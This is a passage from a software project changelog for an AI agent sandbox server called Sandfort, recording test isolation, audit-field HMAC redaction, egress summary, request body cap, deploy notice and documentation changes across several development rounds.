- Docs (`site/index.html`, `docs/connect-guide.md`, `marketing/pilot/beta-connect-guide.md`, `docs/operations.md`, `src/sandfort/preflight.py`, `site/docs/guide.html`, `site/docs/operations.html`, `tests/test_docs_copy_r123_b259_b260_b261.py`, text only, not breaking, B259, B260, B261). The landing lede no longer says "laptop": the same package runs as one process with SQLite on one machine with a Docker daemon, or as separate api and worker roles. The connect guide says `sandfort-mcp` 0.1.3 is in the source tree but not on PyPI, where the newest version is 0.1.2 with 17 tools (registry read 2026-12-09), and that 0.1.3 needs `sandfort-sdk` 0.1.0b97 or newer. `docs/operations.md` and the one-line prod start refusal in `preflight.py` (`UNKEYED_AUDIT_CHAIN_MESSAGE`) now say that an audit row written without `SANDFORT_AUDIT_CHAIN_KEY` keeps only the byte length of `command`, `code` and `args` (round 122, B199). The start warning in `config.py` for an operator who acknowledges an unkeyed chain does not say this yet. The landing page is not live until the next landing redeploy.
- Tests (`tests/test_host_setup_r59.py`, `tests/test_test_isolation_b255_b257.py`, test only, not breaking, B255). The two host setup reminder tests ran `deploy/redeploy-beta.sh --print-host-setup-command` with the developer's environment. They now run it through `sandboxed_env` (round 122, B213), so a real `kubectl` and `KUBECONFIG` are never reached. A new guard reads every `tests/test_*.py` and fails on a subprocess call that names the deploy script, or sources a script, without an `env=` keyword. A run with `--help` or `bash -n` is exempt, because the script answers those before any `kubectl` call.
- Tests (`tests/test_egress_summary_worker_pg_b5.py`, `tests/test_egress_summary_e2e_pg_b5.py`, `tests/test_test_isolation_b255_b257.py`, test only, marked docker, not breaking, B257). Each Postgres egress summary test now gets a private database: a migrated template is built once per server under `pg_advisory_lock`, every test runs on `CREATE DATABASE ... TEMPLATE` of it, and the database is dropped with `WITH (FORCE)` afterwards. A new docker test shows that two private databases share no rows. Each module already had its own container, so the change removes collisions between tests of one module.

#### Round 122 (after tag v0.1.0-beta.97)
- Tests (`tests/code_context_sleeper_support.py`, `tests/test_code_context_ready_sleeper.py`, `tests/test_code_context_interrupt.py`, `tests/test_code_context_polish_r64.py`, test only, no change to the server, not breaking, B262). Four interrupt script tests timed out in one full run because their stand-in kernel ignored SIGINT. A pytest started as a background job from a shell without job control inherits SIGINT as ignored, the ignored disposition survives exec, and Python then installs no KeyboardInterrupt handler, so the sleeper lived on after the interrupt script signalled it. The shared sleeper now installs `signal.default_int_handler` itself before it reports ready, and a new test checks that it dies on SIGINT with SIGINT ignored in the runner. The real kernel installs its own handler (`src/sandfort/toolbox/code_context_kernel.py`), so sandboxes were not affected.
- Docs (`docs/connect-guide.md`, `marketing/pilot/beta-connect-guide.md`, `site/docs/guide.html`, `sdk/typescript/README.md`, text only, not breaking, B263). The connect guide said `@sandfort/sdk` 0.3.0 from release `0.1.0b97` is on npm, and the TypeScript SDK README called 0.3.0 the version on npm. npm `latest` is still 0.2.6. The guide now says 0.2.6 is the published version and 0.3.0 is not on npm yet, and the README says 0.3.0 is the version from release 0.1.0b97.
- Tests (`tests/conftest.py`, `tests/test_env_isolation_b201.py`, test only, no change to the server, not breaking, B201). A chain or signing key exported in the developer shell no longer reaches the tests. An autouse fixture in `tests/conftest.py` removes `SANDFORT_AUDIT_CHAIN_KEY`, `SANDFORT_AUDIT_SIGNING_KEY` and `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED` around every test with `monkeypatch.delenv`, so a test that wants a key still sets it itself with `monkeypatch.setenv`. Before, with the chain key exported, `tests/test_audit_chain.py::test_recorded_rows_link_to_their_predecessor` failed on a hash mismatch because every row became an HMAC row. The new test runs that test in a subprocess with a 40 character key in the environment and checks that the three variables are absent inside a test.
- Tests (`tests/redeploy_sandbox_support.py`, `tests/test_redeploy_sandbox_env_b213.py`, `tests/test_docs_configmap_split.py`, `tests/test_redeploy_egress_r63o.py`, `tests/test_redeploy_status_retry_b22.py`, `tests/test_release_polish_r59.py`, `tests/test_redeploy_notice_b230.py`, test only, not breaking, B213). The sandboxed environment for sourcing `deploy/redeploy-beta.sh` (a stub `kubectl` first on `PATH` that exits 97 and leaves a marker, and a `KUBECONFIG` that names an empty file) moved out of `tests/test_docs_configmap_split.py` into `sandboxed_env` in `tests/redeploy_sandbox_support.py`. The egress, status retry, release polish and notice tests now source the script with it, so a later change to a sourced function cannot reach the beta cluster from a machine with a live kubeconfig. `tests/test_redeploy_sandbox_env_b213.py` pins the stub and the kubeconfig and scans the three files for a `subprocess.run` that sources the script or names it as the program to run without `env=`. The `--help` run in `tests/test_redeploy_egress_r63o.py` and the `--print-host-setup-command` run in `tests/test_release_polish_r59.py` now pass the sandboxed environment too.
- Tests (`tests/test_docs_configmap_split.py`, test only, not breaking, B216). `mypy --strict tests/test_docs_configmap_split.py` went from two errors to none. `result` in `_apply` is annotated `dict[str, Any]`, and the `docs_volume_patch` import carries `# type: ignore[import-not-found]` before its `# noqa: E402`, because `scripts/` is not on the mypy path. The test gate is still `pytest`, the mypy gate does not cover `tests/`.
- Tests (`tests/fd_reserve_harness.py`, `tests/test_fd_reserve_settle_r122.py`, test only, not breaking, B239). `test_a_terminal_websocket_holds_one_client_descriptor_on_the_fake_driver` once measured 394 descriptors with the streams and 362 with the terminals, so the terminals phase read minus 32. The cause was the 40 idle keep-alive connections, not descriptors still closing: uvicorn closes an idle keep-alive connection after its default `timeout_keep_alive` of 5 seconds, and the keep-alive, stream and terminal stages with their settles can run longer than that. `measure()` now serves both uvicorn servers with `KEEP_ALIVE_TIMEOUT_S` (600), and a new test runs it with a 2 second settle and expects the keep-alives and terminals to add their own count. `settled()` also waits `SETTLE_S`, then re-reads every `SETTLE_POLL_S` until three consecutive reads agree, with a deadline of `SETTLE_DEADLINE_S` after which it returns the last count. That wait is a guard against slow closes and was not the fix. The tests feed a falling sequence of 394, 380, 362, 362, 362 and expect 362, feed two equal reads followed by a drop, and check that a count that never settles is returned at the deadline.
- Docs (`scripts/export/AGENTS.public.md`, `tests/test_mypy_gate_b181.py`, text only, not breaking, B202). The build list of the public `AGENTS.md` template named only `mypy --strict src/sandfort`. It now also names `MYPYPATH=sdk/python/src .venv/bin/python -m mypy --strict cli/src/sandfort_cli` and `.venv/bin/python -m mypy --strict sdk/python/src/sandfort_sdk`, with the note that the CLI imports `sandfort_sdk`, which is not installed next to the server. `tests/test_mypy_gate_b181.py` now reads the template too and fails when it names fewer than the three targets or a CLI command without the `MYPYPATH` prefix. The public CI line stays with B181.
- Tooling (`pyproject.toml`, `tests/test_domain_import_contract_b212.py`, not breaking, B212). The import-linter contract "domain depends on stdlib and pydantic only" did not forbid the packages `egress`, `proxy`, `routing`, `observability`, `migrations` and `testing` or the top-level modules `config_auth`, `config_egress`, `config_parse`, `config_runtime`, the `admin_*` modules, `audit_signing`, `exec_transcript`, `fd_limit`, `logging`, `main`, `preflight` and `wiring`. All 24 are now in `forbidden_modules` and `lint-imports` reports 5 kept, 0 broken, so no domain module imports any of them. The new test computes the parts from `src/sandfort` and fails with the missing names when a new package or module is not on the list.
- Config (`src/sandfort/config_parse.py`, `src/sandfort/config_auth.py`, `src/sandfort/config_egress.py`, `src/sandfort/config.py`, `tests/test_config_parse_boolean_b214.py`, not breaking, B214). One `parse_boolean(source, name, default)` in `config_parse.py` replaces the three copies of the boolean env parser (the closure in `Settings.from_env`, `_boolean` in `config_egress.py` and `audit_chain_accept_unkeyed_from` in `config_auth.py`). `TRUE_WORDS` and `FALSE_WORDS` moved to `config_parse.py` and stay importable from `config_auth` and `config` as the same objects. Accepted words and the error text (`SANDFORT_X must be a boolean, got 'maybe'`) are unchanged. `config.py` shrank from 751 to 744 lines and its entry in `tests/file_size_allowlist.json` was lowered.
- Audit (`src/sandfort/services/audit.py`, `tests/test_audit_keyed_digest_b199.py`, BREAKING, B199). The audit details under `command`, `code`, `args`, `cmd` and `token` were stored as an unsalted `{"sha256": "redacted-sha256:<hex>", "length": n}`, so a reader of the row could confirm a short value such as `mysql -pSECRET` by hashing a guess. Round 119 (B192) had keyed only `stdin` and the `args` of a code run for an organization listed in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS`. Every one of these keys now gets the same entry shape: with `SANDFORT_AUDIT_CHAIN_KEY` set it is `{"hmac_sha256": "redacted-hmac-sha256:<hex>", "length": n}`, and without the chain key it is `{"length": n}`. The HMAC-SHA256 (`field_digest` in `src/sandfort/services/audit.py`) is under a per-organization key derived from the chain key with the label `sandfort/audit/field-digest/v1`, apart from the B192 key, and it covers the value's place in the details (the JSON list of keys from the top, `null` for a list item) and a type tag (`s`, `b` or `j`) as well as the value. So a value under one of these names inside a mapping the caller chooses, such as a sandbox label called `stdin` or `token`, never gives the digest of an exec input, a command never gives the digest of the same text sent as stdin, and an argument list never gives the digest of its JSON text. This covers the command and `argv` of an execute, the code and `argv` of a code run for every organization, the command of a session exec (`toolbox.session.exec`) and the code of a code context run (`toolbox.code_contexts.run` and `run_stream`, both driven through the routes in the tests). No unsalted digest is written for these keys any more, also not when `redact_details` is called without an organization, which then keeps only the length. BREAKING for a client that reads `details.command.sha256`, `details.code.sha256`, `details.args.sha256`, `details.cmd.sha256` or `details.token.sha256`: read `hmac_sha256` and `length` instead. Rows written before are not rewritten and keep their unsalted digest, so a guess can still be confirmed against them. `audit-verify` is unaffected, because the chain covers the stored details whatever their shape. Limits: the holder of the chain key can compute the value of any candidate, a principal with `toolbox` and `audit:read` in the same organization can confirm a guess of an exec input with one call per guess, a principal who can set labels and read the audit log can do the same for a label value at the same place, and the byte length is exact. Without the chain key a row keeps only the length, so it no longer shows which command, code or argument list ran. `docs/governance.md`, `docs/audit-for-reviewers.md`, `docs/security.md` and `docs/connect-guide.md` now say so, and the old-shape assertions in `tests/test_audit.py`, `tests/test_exec_transcript_b1.py` and `tests/test_code_contexts_api.py` expect the new shape.
- Docs (`docs/operations.md`, `tests/test_auth_failure_limit_ipv6_b190.py`, text only, not breaking, B196). The env table row of `SANDFORT_AUTH_FAILURE_LIMIT_PER_MINUTE` now says that an IPv6 client counts as its /64, that an IPv6 address which carries an IPv4 address counts as that IPv4 address (the local-use prefix `64:ff9b:1::/48` keeps its exact address), and that a block refuses valid keys too, so the limit stays off or goes to the edge when clients share a /64. B190 had put this only in the long paragraph of `docs/operations.md` and in `docs/security.md`. Two tests read the row and fail without the /64 sentence. `site/docs/` is rebuilt with the round.
- Docs (`.context/known-issues.md`, record only, no code change, B198). A new entry records that `peer_bucket_key` keys an IPv4-mapped, 6to4, Teredo or NAT64 `64:ff9b::/96` peer on the embedded IPv4 address, so a party on the path or a translator operator can spend the budget of a victim IPv4 address in the auth failure and exchange limiters. An off-path sender cannot, because it never finishes the handshake. It is a design limit and the entry names the accepted mitigation.
- Docs (`marketing/pilot/beta-connect-guide.md`, `tests/test_pilot_guide_in_sync_b207.py`, `scripts/export_public.sh`, private copy, not breaking, B207). The pilot copy of the connect guide is now `docs/connect-guide.md` byte for byte, which replaces 184 changed lines (145 added, 39 removed). The support address in it changes from the old `office@polygon.rs` to `office@sandfort.dev`, as the docs guide already had it. The new test fails with the line `cp docs/connect-guide.md marketing/pilot/beta-connect-guide.md` when the copies differ, and skips when the private copy is absent. The test is listed in `EXCLUDES` of `scripts/export_public.sh`, because its message names the private path.
- Egress summaries (`src/sandfort/domain/loss_intervals.py`, `src/sandfort/db/models/egress_summary.py`, `src/sandfort/migrations/versions/r0032_egress_summary.py`, `src/sandfort/db/repositories/egress_reporters.py`, `src/sandfort/domain/egress_summary_rules.py`, `tests/test_egress_loss_intervals_b5.py`, BREAKING for a development database already on migration 0032, B210). A reporter row kept one loss interval, `loss_since` and `loss_until`, which a new loss widened to the earliest start and the latest end, so two losses an hour apart marked every window between them incomplete. The row now keeps `loss_intervals`, a JSON list of at most 8 intervals (`MAX_LOSS_INTERVALS`). Intervals that overlap or touch merge, and a ninth separate interval makes the two neighbours with the smallest gap merge, so the covered time only grows and no row is marked complete that a loss touched. Rule c reads every interval, and `carried_from` reaches back to the start of each interval that touches the window. `store_loss` reads the list under the row lock (`SELECT ... FOR UPDATE`) and merges in Python. `clear_losses` reads the non-empty lists without a lock, then locks in `instance_id` order only the rows that hold an interval ending before `written_through`, reads them again under the lock and drops those intervals, so a report of a proxy whose intervals are all current never waits on the closer. A stored list that does not parse raises `InternalError` naming the reporter instead of a bare `ValueError`. Migration 0032 changed in place because no release carries it (the beta is on 0031), so a development database already migrated to 0032 needs a reset (downgrade to 0031 and upgrade again, which drops the three egress summary tables and their unwritten counts). Limit: a window between two losses is still marked when more than 8 separate losses are pending and the merge closes the gap over it. Docker-marked Postgres tests in `tests/test_egress_loss_intervals_b5.py` cover the merge and the clear, five concurrent `store_loss` calls on one row, a `clear_losses` that waits behind a report and keeps its new interval, and a `clear_losses` that does not wait on a locked row whose intervals are all current. The same lane fixed a flaky test (B249, test only): the `future` case of `test_an_unsigned_request_reads_no_body` in `tests/test_egress_report_route_b5.py` signed 31 s ahead against the 30 s window, so a second that ticked before the route read the clock let the header pass with 200. It now signs 60 s ahead.
- Tests (`tests/test_egress_report_route_b5.py`, test only). The `future` case of `test_an_unsigned_request_reads_no_body` signed at the current second plus 31 against a window of 30 s, so the route accepted the header with a 200 and the test failed whenever a second ticked before the route read the clock. It now signs 60 s ahead.
- Fix (`src/sandfort/workers/egress_summary.py`, `src/sandfort/db/repositories/egress_summary.py`, `tests/test_egress_summary_closer_listing_b5.py`, not breaking, B217). The egress summary closer listed its closed (org, window) groups once per batch of at most 50 buckets, so a pass over N closed buckets read about N squared divided by 50 rows. `closed_windows` now takes an optional keyword `after` (a keyset on `window_start`, `window_end` and `org_id`, the positional `closed_through` and `limit` are unchanged), and the closer walks the groups once in order, closing each batch by batch before it moves on. A pass over 120 buckets in one group plus a second group lists the groups three times. A group whose batch fails is still left for the next pass and hides no later group. A listing that returns a group not after the previous one ends the pass with an error log line, so a broken keyset cannot loop. The test caps the listing calls, so a keyset that does not advance fails at once and does not hang.
- Fix (`src/sandfort/egress/http_bridge.py`, `tests/test_egress_report_stop_bridge_b5.py`, not breaking, B221). The proxy stop is now tested with a real TLS bridge tunnel open (real `EgressProxy`, real `TlsBridge`, loopback handshakes, `http_bridge.counting`). A quiet bridged tunnel is cancelled before the seal, a refusal counted just before the signal is in the sealed body once, and the stop ends within its budget. The test found that a client reset made `serve_http` raise `ConnectionResetError` into the proxy handler, so `serve_http` now ends the tunnel quietly on any `OSError` (the idle `TimeoutError` already did), and a bad TLS record from the client is tested too. No decision is counted differently, because a tunnel that ends adds nothing to the tally. A bridged tunnel that ends on a connection error no longer writes the `drop ... reason=connection error` log line of the proxy handler, which matches the plain relay.
- Tests (`tests/test_egress_summary_e2e_unknown_b5.py`, `tests/test_egress_summary_e2e_pg_b5.py`, test only, B223). A hand-built signed report with a well-formed class outside `PER_SANDBOX_CLASSES` now reaches the closed row as `unknown` and never as a `denied` key, and the audit chain verifies. Scenario one of the end-to-end flow also runs on the `test_postgres` database (marked docker), with its windows hours in the real past.
- Tests (`tests/test_egress_summary_chain_key_b5.py`, test only, B224). One window is driven through the report client, the api and the closer with `SANDFORT_AUDIT_CHAIN_KEY` set, and `audit-verify` of `sandfort.admin_cli`, run in process through Typer's `CliRunner`, exits 0 over the rows the closer wrote. A different chain key and a row changed after it was written both exit 3.
- Tests (`tests/test_egress_summary_carried_e2e_b5.py`, test only, B228). A report that arrives after its window closed is carried end to end: the open row has `allowed` 0, `carried` 2, `lost` 1, `carried_from` set to the start of the earlier window and `complete` false.
- Server (`src/sandfort/api/routes/egress_policy.py`, `src/sandfort/api/middleware/body_limit.py`, `tests/test_egress_policy_route_body_cap_b206.py`, `tests/test_egress_report_text_guard_b5.py`, not breaking, B206). `POST /internal/egress/v1/policies` and `/internal/egress/v2/policies` said they check the request header before the body is read, but `TextGuardMiddleware` read and parsed the whole body first, up to the 16 MiB body limit, before the route answered an unsigned 401. The two paths are now in `UNREAD_PATH`, so the text guard reads nothing from them. The route reads its own body after the header form and freshness check and before the MAC, under a cap of 64 KiB (`MAX_BODY_BYTES`, a legitimate body is about 10 KiB with up to 256 ids): a declared length over the cap is an unsigned 413 without a read, so is a streamed body that crosses it, and a read that stalls past 10 s is an unsigned 408. A request with a missing, malformed or stale header now consumes no body byte. The new test counts the `receive` calls and bytes of real ASGI calls against `create_app()` for both paths. At most 16 body reads run at once in a process (`BODY_READ_PLACES`, the report route's limit) and a request that finds no place is an unsigned 503 `busy`. The request MAC is checked against the clock read after the body, so a header cannot outlive its 30 s window while the body trickles in. A sandbox id must match `[A-Za-z0-9_]{1,64}` and a body nested past the parser's depth is a 422, where the text guard's checks used to run and a deeply nested signed body would have been a 500. A body between 64 KiB and 16 MiB that used to reach the MAC check and answer 401 or 422 now answers 413, and no proxy sends one.
- Server (`src/sandfort/api/egress_report_access_log.py`, `src/sandfort/api/optional_routes.py`, `tests/test_egress_report_access_log_b5.py`, not breaking, B227). A refused request on `POST /internal/egress/v1/reports` (an unsigned 401, 408, 413 or 503, or a method other than POST, which answers 405 to a caller without the secret) was counted in a log line written at most once a minute, but the access log still wrote one `request completed` line per request, so a caller without the secret grew the api log by one line per request. A filter on the `sandfort.access` logger now lets one such line through a minute and puts the number of held back lines on the next line that passes as `suppressed`. A 200 or a 422 of the report route, every other route and the HTTP metrics are not touched, and the metrics still count every request. `include_optional_routes` installs the filter only when the report route is mounted and replaces its earlier instance instead of stacking a second. The ingress controller's own access log is not covered. A request with a trailing slash on the path, which answers 307 under the route `unmatched`, was not covered in this round, because the access log record carries no path. Round 123 (B254) covers it.
- Site (`site/audit-chain-verification-ai-agent-sandbox.html`, `site/anthropic-siren-agent-sandbox.html`, `tests/test_site_audit_digest_copy_b200.py`, text only, not breaking, B200). The two articles no longer call the stdin digest unsalted. They now say that in 0.1.0b97 the stdin of an exec keeps a per-organization HMAC digest (only its length without `SANDFORT_AUDIT_CHAIN_KEY`), that command text, code and args keep an unsalted SHA-256 digest and the byte length, that the args of a code run are keyed only for an organization the operator lists in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS`, that for such an organization the row also keeps the redacted command text or code in `command_text` (cut to 512 characters, with the digest taken over that text, off by default), and that rows written before 0.1.0b97 keep an unsalted digest in the stdin field. The wording follows `docs/governance.md` and is scoped to the released build. The pages are not live until the next landing redeploy.
- Site (`site/compare.html`, `tests/test_site_nav_b235.py`, not breaking, B237). The Developers footer list of the comparison page now links the seven articles after the Comparison item, with the same hrefs and labels as the other pages. The `FOOTER_WITHOUT_ARTICLES` exception is gone from `tests/test_site_nav_b235.py`, so every page with a footer must link every article. The page is not live until the next landing redeploy.
- Site (`site/index.html`, `tests/test_site_bench_wording_b240.py`, text only, not breaking, B240). The first benchmark host is named by its conditions and not as a laptop. The ledger line reads `create p50 107 ms macOS arm64 / 248 ms beta VM, one run each, not an SLO` and the measured block reads `macOS arm64, 2026-11-01, Docker 29.8.2`. The Linux run keeps the note that its isolation tier was not recorded. No number changed, and the stray semicolons in that measured block are now full stops. The page is not live until the next landing redeploy.
- Site (the ten pages with the top bar: `site/index.html`, `site/compare.html`, `site/privacy.html` and the seven articles, `tests/test_site_nav_fit_b241.py`, CSS only, not breaking, B241). A new `@media (max-width:360px)` rule makes the `.nav .btn` button, the `.nav .brand` text and the `.nav .mark` smaller, cuts the button padding to 8 px and narrows the `.nav .in` gap to 10 px. The brand rules are scoped to `.nav`, so the footer brand keeps its size. In Chromium with a forced classic 15 px scrollbar at 320 px the right edge of the button moved from 317 px to 289 px against a client width of 305 px. Firefox and Safari were not measured. The measurement at 1061 px showed that the nav and its links fit and that the 4 px of extra document width comes from the corner marks of `.sec::before` and `.sec::after`, which the body `overflow-x:hidden` clips, so the nav-links breakpoint stays at 1060 px and the 1061 px item is explained, not changed. The pages are not live until the next landing redeploy.

#### Round 121 (after tag v0.1.0-beta.97)
- Ops (`deploy/redeploy-beta.sh`, `docs/operations.md`, `tests/test_redeploy_notice_b230.py`, `tests/test_redeploy_notice_validation_b230.py`, not breaking, B230). The `api` target of the maintainer's deploy script now announces a planned restart itself, which `docs/beta-terms.md` section 2 promises at least two minutes ahead. It reads `data.notice` from `GET /v1/status` and stops if a notice is already up or the status cannot be read, writes a one-line notice to the notice file on the VM, checks that `data.notice` shows it, builds or pulls the images inside the window, waits until `NOTICE_WINDOW_S` seconds (default 120, 0 to 99999) have passed since that check, recreates `api egress`, and after the live checks clears the notice and checks that it is gone. `NOTICE_TEXT` replaces the default message (one line, at most 1000 bytes, no control characters, not empty after trimming and after a leading `degraded:`). Both settings are checked before any target of `all` does work. `--no-notice` skips the step for an unplanned restart. A failed image build or pull now stops the deploy before the restart on its own line. Limits: the default notice has no `degraded:` prefix, so `status` stays `ok` during the window. A deploy that dies after the write prints that the notice may still be up, with the command that clears it, and does not clear it itself. The fault-injection line that the api adds on its own is not treated as an existing notice. The `egress`, `docs`, `landing`, `nginx` and `rollback` targets post no notice. `docs/operations.md` named a setting `NOTICE_LEAD_S` that never existed and now names `NOTICE_WINDOW_S`. The step has run only against stubs in the tests, not against the beta.
- Tests (`tests/test_toolbox_git_pull_split_real_b97b.py`, test only, no change to the server, B229). The public CI run for the `v0.1.0-beta.97` commit failed on one test, `test_a_filter_runs_during_the_merge_without_the_helper[process]`, which expected 409 and got 200. Git 2.56.1 on the CI runner logs a failed handshake of a `process` filter that is not `required` and checks the file out unfiltered, where git 2.39.5, 2.43.7 and 2.49.1 fail the checkout. The test now accepts either outcome and keeps both security checks (the filter saw no credential helper, the token is not in the response). A new test sets `filter.<name>.required`, which is what Git LFS sets, and asserts 409 on every git, so the documented 409 for LFS objects on a private endpoint that needs the token stays covered.
- Site (new page `site/control-plane-crash-mid-create-ai-agent-sandbox.html`, source `marketing/content/control-plane-crash-mid-create-ai-agent-sandbox.md`, `site/sitemap.xml`, `site/llms.txt`, footer links on every page, the landing ConfigMap list in `deploy/redeploy-beta.sh`). An article on what the reconciler does when the control plane stops in the middle of a create: the crash points, the lease recovery of jobs mode, the chaos suite, and the gap of the default mode stated in the text. A delete of a row that is still `creating` moves it to `destroyed`. The page is not live until the next landing redeploy.
- Site (`site/privacy.html`, text only). The privacy page now matches the code and the beta terms: planned upgrades follow the beta terms, the audit sentence names its exceptions and the stored fields, the analytics text lists what Umami records on `sandfort.dev` and `docs.sandfort.dev`, and the page names the web server logs, the Redoc script loaded from jsDelivr, the beta request mail, the proxy variables the HTTP library honours, the issue report tools of `sandfort-mcp` 0.1.3 and the PyPI download by `uvx`. It says that the server makes no call to the maintainer and has local metrics and tracing, not usage reporting. The owner's approval of the text is still open (B231).
- Site (ten `site/*.html` pages, `tests/test_site_nav_b235.py`, B235). The top bar carried ten links on eight pages, which did not fit at 1440 px, so link text wrapped to two or three lines. The top bar is now the five section links plus Comparison on every page, every article stays linked from the footers, and the nav link rule has `white-space:nowrap`. The footer of `site/compare.html` still links no article.
- Site (seven article pages, `tests/test_site_mobile_overflow_b236.py`, B236). Five article pages were wider than a phone viewport (at 320 px the content was 358 to 416 px wide), and the page body hides horizontal overflow, so text was cut off at the right edge. Inside the `max-width:680px` rules, inline code and long tokens such as a path or a URL now break, and code blocks keep scrolling inside their own box. Measured after the change at 320, 360, 375, 390 and 414 px: no page is wider than the viewport. Layout at 1061, 1200 and 1440 px is unchanged. Not measured between 681 and 1060 px.
- Docs (draft notice only, nothing sent). `marketing/pilot/notice-2026-12-beta-terms-amendment.md` follows the release of `0.1.0b97` in the present tense and gets a group "Two earlier changes you may not have picked up": the SDK audit verification facades default to the caller's organization since B60 (`expected_org_id=ANY_ORG`, `anyOrg: true`, `require_content_bound=False`, `requireContentBound: false`, and the CLI `sandfort audit verify-head` has no default organization and takes `--expect-org`, `--any-org` and `--allow-legacy-head`), and a push or pull with `remote_url` needs a plain `branch` since B109 (422 with `details.field` `branch` otherwise).
- Docs (`docs/operations.md`, `docs/governance.md`, `docs/security.md`, text only, B244). The three paragraphs on the egress traffic summaries of round 120 said the feature is "not on the hosted beta `0.1.0b96`". The hosted beta runs `0.1.0b97` since 2026-12-07, and round 120 is not in that build either, so the sentences now name `0.1.0b97`. `site/docs/` is rebuilt.

#### Round 120 (after tag v0.1.0-beta.97)
- B5 phase 2b settings (`src/sandfort/config.py`, `src/sandfort/config_egress.py`, `tests/test_config_egress_report_b5.py`, not breaking). `Settings` gets `egress_report_route_enabled` (`SANDFORT_EGRESS_REPORT_ROUTE_ENABLED`, api, default off) and `egress_summary_window_s` (`SANDFORT_EGRESS_SUMMARY_WINDOW_S`, api and worker, default 3600). The window must be 900, 1800 or 3600; any other value, including 0 and 1200, fails at load with `SANDFORT_EGRESS_SUMMARY_WINDOW_S must be one of 900, 1800 or 3600`. Nothing reads either setting yet and no report route exists in this change, so a deployment that sets neither behaves as before and has nothing to do. The egress probe and policy route parsing moved from `config.py` into `config_egress.py` with the same defaults and error texts, so `config.py` stays at 751 lines. One limit: when several variables are invalid at once, the first error reported may differ from before, because the route flags are now read together with the probe settings.
- Ops (`deploy/redeploy-beta.sh`, `docs/operations.md`, `tests/test_docs_configmap_split.py`, `tests/test_docs_site_build.py`, not breaking, B203 room). The docs target moves `security.html` from the pages ConfigMap `sandfort-docs` to the second ConfigMap `sandfort-docs-spec`, which now holds `openapi.json`, `guide.html` and `security.html`. Measured on the built site after this change: the pages ConfigMap goes from 754,722 to 675,749 bytes (224,251 bytes of room under the 900,000 margin) and the second one from 718,644 to 798,161 (101,839 of room). `deploy_docs` keeps writing the second ConfigMap first, then the pages one. Kubernetes merges the sources of a projected volume in order and a later source overwrites an earlier one (`pkg/volume/projected/projected.go`, read on master, not measured on the beta's k3s). The live volume lists `sandfort-docs` first, so between the two writes `security.html` is in both ConfigMaps and the copy in `sandfort-docs-spec` is served. The page is never missing. Both ConfigMaps are already sources of that volume, so the Deployment is not patched. The docs live check now also waits for `security.html`. Nothing to do for a user, the docs URLs do not change. The maintainer runs `deploy/redeploy-beta.sh docs` once. New tests check that every built page is in exactly one ConfigMap, the write order, the live check of `security.html`, the 900,000 margin of each ConfigMap and the room floors (140,000 bytes in the pages ConfigMap, 60,000 in the second one, which leaves `security.html` about 40,000 built bytes to grow), and every test that sources the script for `deploy_docs` runs with a failing stub `kubectl` first on PATH and an empty kubeconfig. Limits: the room across both ConfigMaps is about 326,000 bytes, so B203 stays open and a third ConfigMap is the lasting remedy. If the second write fails, `security.html` stays in both ConfigMaps (79,517 dead bytes in the pages one) until the next run. On a cluster where the docs volume is not yet projected, the pages are served without `openapi.json`, `guide.html` and `security.html` from the pages write until the Deployment patch.
- B5 phases 2b and 3, window math (lane R120-W1-B, internal only, nothing calls it yet, nothing to migrate or configure). New pure modules `src/sandfort/domain/egress_summary.py` and `src/sandfort/domain/egress_summary_rules.py` (standard library only) hold the rules the report route and the closer of later lanes will use. Windows are UTC multiples of 900, 1800 or 3600 s, and a tally end on a boundary belongs to the later window. A window closes 605 s after its end. A body whose window is already closed is carried into the open window of the database clock. The five sequence rules run in order: seq 1 without a reporter row counts, a higher seq without a row is lost-only and stores its seq, digest and tally end, the same seq and digest within 65 s of the stored tally end is a resend (also for an ended reporter), the next seq counts unless the reporter ended, and everything else is a conflict that writes a loss interval unless the seq is lower. A counted body more than 6 days old becomes lost-only. Loss origins follow design note 4.3 step 7, are moved 65 s earlier and are clamped to 7 days before the receive time. A stored loss interval is replaced only when it ends strictly before `written_through`. The completeness rules a to e and `carried_from` follow design note 4.5, with the silence rule allowing 65 s and per-entry `dropped` never making a row incomplete. Row details carry exactly the documented keys, with no instance id, host or class name outside the per-sandbox set (the count of such a name goes to `unknown`), and every count saturates at 2^53 - 1. Limits: the clock values come from the caller, so the "N is always open" guarantee depends on the database clock the later lanes pass in. Tests first in `tests/test_egress_summary_window_b5.py`, `tests/test_egress_summary_sequence_b5.py` and `tests/test_egress_summary_rules_b5.py`.
- B5 phase 4 groundwork (lane R120-W1-C, wire, tally and proxy settings only, nothing sends a report or mounts the route yet). `src/sandfort/egress/report_wire.py`: the request header `X-Sandfort-Egress-Auth` is now `t=<unix>,d=<hex sha256 of body>,s=<mac>`, so `verify_report_header` checks form, freshness and MAC without the body and returns the digest, and `body_matches` compares the body with it in constant time (`verify_report_request` is the two together). The body gains `v` (1, anything else is refused), `lost_age_s` and per-entry `lost`, and the top-level `dropped` of phase 2a is renamed `unattributed_lost` (per-entry `dropped` keeps its meaning). New `src/sandfort/egress/report_ack.py`: the ack `{"seq":n,"applied":bool,"conflict":bool}` and the reject `{"rejected":true}` with strict parsers that accept only the exact compact bytes, `report_content_digest` (SHA-256 of the body without `nonce`, `age_s` and `lost_age_s`) and `read_envelope`, which reads `v` (0 to 999 only) and `instance` from a refused body and never raises. `src/sandfort/egress/summary.py`: `EgressTally.seal()` returns the open tally with its monotonic start and seal times and resets it and the unattributed count in one call, `freeze()` keeps later counts out of every tally and counts them in `stop_late`, `counted_since_seal` and `started_at` are exposed, a tally fault now adds 1 to the unattributed count, and `TallySnapshot.dropped` is renamed `unattributed_lost`. `src/sandfort/egress/proxy_limits.py`: two proxy settings, `SANDFORT_EGRESS_REPORT_S` (0 = off and the default, otherwise 10 to 300, and a value above 0 without `SANDFORT_EGRESS_POLICY_URL` stops the proxy at start with exit 2) and `SANDFORT_EGRESS_REPORT_TIMEOUT_S` (1 to 30, default 10). After review the wire has one spelling of the request header (`t` without leading zeros, `s` exactly 43 characters, no surrounding blanks, at most 130 characters, checked before any regex), `seq` starts at 1 in a report and in an ack, an ack is never both applied and a conflict, `body_matches` returns false for a non-ASCII digest instead of raising, and `EgressTally.freeze_and_seal()` takes the stop seal in one call. What a user must do: nothing, both settings default to off and nothing reads the new interval yet. Limits: the wire changed in place, so a phase 2a body or header no longer verifies or parses, which is safe only because nothing sent or mounted phase 2a. Tests first in `tests/test_egress_report_header_b5.py`, `tests/test_egress_report_lost_wire_b5.py`, 